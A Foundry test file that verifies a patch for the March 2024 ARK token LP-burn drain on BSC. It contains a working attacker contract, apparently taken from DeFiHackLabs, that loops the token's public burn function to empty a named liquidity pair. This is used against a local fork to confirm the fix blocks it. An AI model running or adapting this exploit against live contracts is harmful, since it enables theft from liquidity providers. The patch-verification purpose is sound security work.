// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ARK (BSC, March 2024) LP-burn drain.
//
// The fix (patch/fix.diff): autoBurnLiquidityPairTokens() becomes `internal`. It still
// runs from _transfer() on a sell, at most once per lpBurnFrequency (1 hour), but no
// outside caller can trigger it. The patched runtime in patch/runtime/<address>.hex is
// the patched verified source compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-03-ARK_exp --match-path test/ARK_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IArk is IERC20Like {
    function autoBurnLiquidityPairTokens() external;
    function lastLpBurnTime() external view returns (uint256);
    function lpBurnFrequency() external view returns (uint256);
    function lpBurnEnabled() external view returns (bool);
    function owner() external view returns (address);
    function setAutoLPBurnSettings(uint256 frequencyInSeconds, uint256 percent, bool enabled) external;
}

interface IPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouter {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant ARK = 0xde698B5BBb4A12DDf2261BbdF8e034af34399999;
address constant ARK_WBNB = 0xc0F54B8755DAF1Fd78933335EfCD761e3D5B4a6F;
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The DeFiHackLabs attack from test/ARK_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions. Same calls, same constants.
contract ArkAttacker {
    function run() external {
        uint256 i = 0;
        while (i < 10_000) {
            IArk(ARK).autoBurnLiquidityPairTokens();
            if (IArk(ARK).balanceOf(ARK_WBNB) < 1_700_000_000_000) {
                break;
            }
            i++;
        }
        IERC20Like(WBNB).transfer(ARK_WBNB, 100);
        IArk(ARK).transfer(ARK_WBNB, IArk(ARK).balanceOf(address(this)));
        (, uint256 reserve1,) = IPair(ARK_WBNB).getReserves();
        uint256 arkBalance = IArk(ARK).balanceOf(ARK_WBNB);
        address[] memory path = new address[](2);
        path[0] = ARK;
        path[1] = WBNB;
        uint256[] memory amountOut = IRouter(ROUTER).getAmountsOut(arkBalance - reserve1, path);
        IPair(ARK_WBNB).swap(amountOut[1], 0, address(this), "");
    }
}

contract ARKPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xde698b5bbb4a12ddf2261bbdf8e034af34399999.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_221_235);
        vm.label(ARK, "ARK");
        vm.label(ARK_WBNB, "ARK_WBNB");
        vm.label(WBNB, "WBNB");
        vm.label(ROUTER, "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(ARK, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same seed as the PoC's setUp(): 100 wei WBNB and 4 ARK.
    function _attacker() internal returns (ArkAttacker attacker) {
        attacker = new ArkAttacker();
        deal(WBNB, address(attacker), 100);
        deal(ARK, address(attacker), 4 ether);
    }

    /// Control: the unpatched token lets anyone loop the LP burn and drain the pair's WBNB.
    function test_vulnerable_burnLoopDrainsPair() public {
        ArkAttacker attacker = _attacker();
        uint256 pairWbnbBefore = IERC20Like(WBNB).balanceOf(ARK_WBNB);
        attacker.run();
        uint256 got = IERC20Like(WBNB).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB after", got, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", IERC20Like(WBNB).balanceOf(ARK_WBNB), 18);
        assertGt(got, 377 ether, "vulnerable ARK lets the pair be drained");
        assertLt(IERC20Like(WBNB).balanceOf(ARK_WBNB), 0.001 ether, "pair WBNB is gone");
    }

    /// The patched token: the same attack reverts on its first burn call; the pair is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ArkAttacker attacker = _attacker();
        (uint112 r0, uint112 r1,) = IPair(ARK_WBNB).getReserves();
        uint256 pairWbnb = IERC20Like(WBNB).balanceOf(ARK_WBNB);
        uint256 pairArk = IArk(ARK).balanceOf(ARK_WBNB);
        uint256 dead = IArk(ARK).balanceOf(DEAD);

        vm.expectRevert(bytes(""));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPair(ARK_WBNB).getReserves();
        emit log_named_decimal_uint("patched: pair WBNB reserve", r0After, 18);
        emit log_named_decimal_uint("patched: pair ARK reserve", r1After, 18);
        emit log_named_decimal_uint("patched: attacker WBNB", IERC20Like(WBNB).balanceOf(address(attacker)), 18);
        assertEq(r0After, r0, "WBNB reserve unchanged");
        assertEq(r1After, r1, "ARK reserve unchanged");
        assertEq(IERC20Like(WBNB).balanceOf(ARK_WBNB), pairWbnb, "pair keeps its WBNB");
        assertEq(IArk(ARK).balanceOf(ARK_WBNB), pairArk, "no ARK burned out of the pair");
        assertEq(IArk(ARK).balanceOf(DEAD), dead, "nothing sent to the dead address");
        assertEq(IERC20Like(WBNB).balanceOf(address(attacker)), 100, "attacker gains nothing");
    }

    /// The patched token still runs the LP burn from a sell, at most once per lpBurnFrequency.
    /// At the fork block the owner had the scheduled burn switched off (lpBurnEnabled == false,
    /// which the public function never checked), so the owner switches it on first with the
    /// source defaults (1 hour, 0.3%).
    function test_patched_sellRunsHourlyLpBurn() public {
        _applyPatch();
        assertFalse(IArk(ARK).lpBurnEnabled(), "scheduled burn is off at the fork block");
        vm.prank(IArk(ARK).owner());
        IArk(ARK).setAutoLPBurnSettings(3600, 30, true);
        address seller = makeAddr("seller");
        deal(ARK, seller, 20 ether);
        vm.prank(seller);
        IArk(ARK).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = ARK;
        path[1] = WBNB;

        // Make sure a full burn interval has passed since the last burn.
        uint256 due = IArk(ARK).lastLpBurnTime() + IArk(ARK).lpBurnFrequency();
        if (block.timestamp < due) vm.warp(due);

        // First sell: the scheduled burn runs once (0.3% of the pair's ARK to the dead address).
        uint256 pairArk = IArk(ARK).balanceOf(ARK_WBNB);
        uint256 dead = IArk(ARK).balanceOf(DEAD);
        vm.prank(seller);
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(5 ether, 0, path, seller, block.timestamp);
        uint256 burned = IArk(ARK).balanceOf(DEAD) - dead;
        emit log_named_decimal_uint("patched: LP burn on first sell (ARK)", burned, 18);
        emit log_named_decimal_uint("patched: seller WBNB after first sell", IERC20Like(WBNB).balanceOf(seller), 18);
        assertEq(burned, pairArk * 30 / 10_000, "sell triggers the 0.3% LP burn");
        assertEq(IArk(ARK).lastLpBurnTime(), block.timestamp, "burn time recorded");
        assertGt(IERC20Like(WBNB).balanceOf(seller), 0, "seller is paid in WBNB");

        // Second sell in the same hour: no further burn.
        dead = IArk(ARK).balanceOf(DEAD);
        vm.prank(seller);
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(5 ether, 0, path, seller, block.timestamp);
        assertEq(IArk(ARK).balanceOf(DEAD), dead, "no second burn within lpBurnFrequency");
    }
}
